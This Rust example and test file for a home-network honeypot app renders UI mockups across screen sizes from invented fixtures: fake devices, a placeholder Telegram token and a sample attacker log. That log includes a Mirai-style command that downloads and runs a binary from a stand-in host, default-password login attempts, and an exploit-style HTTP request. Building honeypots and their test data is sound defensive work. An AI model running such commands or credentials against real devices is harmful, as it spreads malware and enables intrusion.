//! Honeypot's real pages into mockups/, on three screens, with people who
//! came by yesterday and today. Nothing leaves this machine.
//!
//!     cargo run --example mockups

use gh0st_app::testing::Driver;
use honeypot::app::{Home, Shared};
use honeypot::engine::{Env, Now};
use std::path::{Path, PathBuf};
use std::rc::Rc;

const SCREENS: [(i32, i32); 4] = [(320, 170), (320, 240), (640, 360), (480, 480)];

/// 14:32 on a day in December, wherever this runs.
fn now() -> u64 {
    // SAFETY: an all-zero tm is valid; mktime reads and fixes it.
    unsafe {
        let mut tm: libc::tm = std::mem::zeroed();
        (tm.tm_year, tm.tm_mon, tm.tm_mday) = (126, 11, 22);
        (tm.tm_hour, tm.tm_min, tm.tm_isdst) = (14, 32, -1);
        libc::mktime(&raw mut tm) as u64
    }
}

fn people(now: u64) -> String {
    let person = |key: &str, rest: &str, ago: u64| {
        format!(
            r#"{{"key":"{key}","first":{},"last":{},{rest}}}"#,
            now - ago - 900,
            now - ago
        )
    };
    let all = [
        person(
            "2857be010203",
            r#""ip":"192.168.1.37","mac":"28:57:be:01:02:03","maker":"Hangzhou Hikvision","name":"Living-room camera","system":"Linux or Android","weight":"alarm","ports":[23,22,3306,80,445],"did":{"visits":9,"logins":214,"scanned":1000,"commands":4,"inside":true}"#,
            120,
        ),
        person(
            "a45e60112233",
            r#""ip":"192.168.1.52","mac":"a4:5e:60:11:22:33","maker":"Apple","net_name":"Annas-MacBook","system":"Apple","weight":"look","ports":[445],"did":{"visits":1}"#,
            8000,
        ),
        person(
            "001788445566",
            r#""ip":"192.168.1.20","mac":"00:17:88:44:55:66","maker":"Philips Lighting","weight":"look","did":{}"#,
            90_000,
        ),
        person(
            "203-0-113-9",
            r#""ip":"203.0.113.9","outside":true,"trusted":true,"weight":"alarm","ports":[80],"did":{"visits":3,"attacks":2}"#,
            200_000,
        ),
    ];
    format!("[{}]", all.join(","))
}

fn log(now: u64) -> String {
    [
        (900, 0, r#""kind":"scan","ports":[21,22,23,80,443,445],"count":1000,"tool":"nmap""#),
        (600, 23, r#""kind":"visit""#),
        (580, 23, r#""kind":"login","user":"root","password":"xc3511""#),
        (570, 23, r#""kind":"login","user":"admin","password":"admin","inside":true"#),
        (560, 23, r#""kind":"command","line":"cd /tmp; wget http://203.0.113.5/bins/mirai.mips -O x; chmod 777 x; ./x""#),
        (300, 3306, r#""kind":"query","text":"SHOW DATABASES""#),
        (120, 80, r#""kind":"attack","line":"GET /cgi-bin/luci/;stok=/locale?form=country""#),
    ]
    .iter()
    .map(|(ago, port, what)| format!(r#"{{"at":{},"port":{port},{what}}}"#, now - ago) + "\n")
    .collect()
}

/// One scene: what is on disk before, and the keys that lead to it.
struct Scene {
    name: &'static str,
    people: bool,
    setup: bool,
    keys: &'static str,
}

const SCENES: &[Scene] = &[
    Scene {
        name: "1-setup-disguise",
        people: false,
        setup: true,
        keys: "",
    },
    Scene {
        name: "2-setup-alerts",
        people: false,
        setup: true,
        keys: "enter",
    },
    Scene {
        name: "3-setup-ready",
        people: false,
        setup: true,
        keys: "enter\n7",
    },
    Scene {
        name: "4-watching",
        people: false,
        setup: false,
        keys: "",
    },
    Scene {
        name: "5-stopped",
        people: false,
        setup: false,
        keys: "5",
    },
    Scene {
        name: "6-home",
        people: true,
        setup: false,
        keys: "",
    },
    Scene {
        name: "7-attacker",
        people: true,
        setup: false,
        keys: "enter",
    },
    Scene {
        name: "8-attacker-facts",
        people: true,
        setup: false,
        keys: "enter\ndown\ndown\ndown\ndown",
    },
    Scene {
        name: "9-log",
        people: true,
        setup: false,
        keys: "enter\n7",
    },
    Scene {
        name: "10-event",
        people: true,
        setup: false,
        keys: "enter\n7\ndown\ndown\nenter",
    },
    Scene {
        name: "11-attacker-menu",
        people: true,
        setup: false,
        keys: "enter\n8",
    },
    Scene {
        name: "12-delete",
        people: true,
        setup: false,
        keys: "enter\ndelete",
    },
    Scene {
        name: "13-disguise",
        people: true,
        setup: false,
        keys: "6",
    },
    Scene {
        name: "14-bait-name",
        people: true,
        setup: false,
        keys: "6\nhome\nenter",
    },
    Scene {
        name: "15-type-name",
        people: true,
        setup: false,
        keys: "6\nhome\nenter\nend\nenter",
    },
    Scene {
        name: "16-decoys",
        people: true,
        setup: false,
        keys: "6\nend\nenter",
    },
    Scene {
        name: "17-alerts",
        people: true,
        setup: false,
        keys: "7",
    },
    Scene {
        name: "18-token",
        people: true,
        setup: false,
        keys: "7\n7",
    },
    Scene {
        name: "19-phone",
        people: true,
        setup: false,
        keys: "7\n5",
    },
    Scene {
        name: "19-pair",
        people: true,
        setup: false,
        keys: "7\n7\ntoken",
    },
    Scene {
        name: "20-settings",
        people: true,
        setup: false,
        keys: "s",
    },
    Scene {
        name: "21-replace-ssh",
        people: true,
        setup: false,
        keys: "s\nenter",
    },
    Scene {
        name: "22-menu",
        people: true,
        setup: false,
        keys: "8",
    },
    Scene {
        name: "23-help",
        people: true,
        setup: false,
        keys: "help",
    },
    Scene {
        name: "23-connected",
        people: true,
        setup: false,
        keys: "7\nconnected",
    },
    Scene {
        name: "24-no-helper",
        people: false,
        setup: false,
        keys: "",
    },
];

fn build(scene: &Scene, (w, h): (i32, i32), root: &Path) -> Driver {
    let now = now();
    let dir = root.join(format!("{}-{w}x{h}", scene.name));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(dir.join("log")).unwrap();
    if scene.people {
        std::fs::write(dir.join("people.json"), people(now)).unwrap();
        std::fs::write(dir.join("log/2857be010203.jsonl"), log(now)).unwrap();
    }
    let env = Env {
        helper: "/nowhere".into(),
        curl: format!("{}/tests/fake-curl.sh", env!("CARGO_MANIFEST_DIR")),
        sudo: "false".into(),
        nmcli: "false".into(),
        clock: Rc::new(move || Now {
            steady: 1000,
            wall: now,
        }),
        dir: Some(dir),
        any_port: true,
        ssh_is_up: Rc::new(|| false),
    };
    let hive = Shared::new(env).unwrap();
    hive.pose_on(
        "192.168.1.9".parse().unwrap(),
        scene.name.ends_with("no-helper"),
    );
    let mut d = Driver::sized(Home::new(hive.clone()), w, h);
    if !scene.setup {
        for k in ["enter", "7", "enter"] {
            d.keys(k).pump(15);
            d.frame();
        }
    }
    for k in scene.keys.lines() {
        if k == "connected" {
            hive.pose_bot(honeypot::telegram::Account {
                token: "123456789:AAFakeFakeFakeFakeFakeFakeFakeFake12".into(),
                chat: 42,
                bot: "my_honey_bot".into(),
                to: "Sam".into(),
            });
            d.pump(20).wait(10_000);
            continue;
        }
        if k == "token" {
            d.set_clipboard(b"123456789:AAFakeFakeFakeFakeFakeFakeFakeFake12");
            d.keys("ctrl+v\nenter").jobs(4000);
            continue;
        }
        d.keys(k).pump(5);
        // A list learns its length as it is drawn.
        d.frame();
    }
    d
}

fn each(mut f: impl FnMut(&Scene, (i32, i32), &mut Driver)) {
    let root = std::env::temp_dir().join(format!("honeypot-mockups-{}", std::process::id()));
    for scene in SCENES {
        for size in SCREENS {
            f(scene, size, &mut build(scene, size, &root));
        }
    }
    let _ = std::fs::remove_dir_all(&root);
}

#[cfg_attr(test, allow(dead_code))]
fn main() {
    let out = PathBuf::from("mockups");
    std::fs::create_dir_all(out.join("other")).unwrap();
    each(|scene, (w, h), d| {
        let path = if (w, h) == SCREENS[0] {
            out.join(format!("{}.png", scene.name))
        } else {
            out.join(format!("other/{}-{w}x{h}.png", scene.name))
        };
        d.save(&path).unwrap();
    });
    println!("wrote {}", out.display());
}

/// Every scene, on every screen, in every palette, under the design lint.
#[test]
fn every_scene_keeps_the_design_rules() {
    let mut found = Vec::new();
    each(|scene, size, d| {
        for p in gh0st_app::gfx::theme::PALETTES {
            d.palette(p.name);
            for f in d.lint() {
                found.push(format!("{} {size:?} {}: {f}", scene.name, p.name));
            }
        }
    });
    assert!(found.is_empty(), "{found:#?}");
}
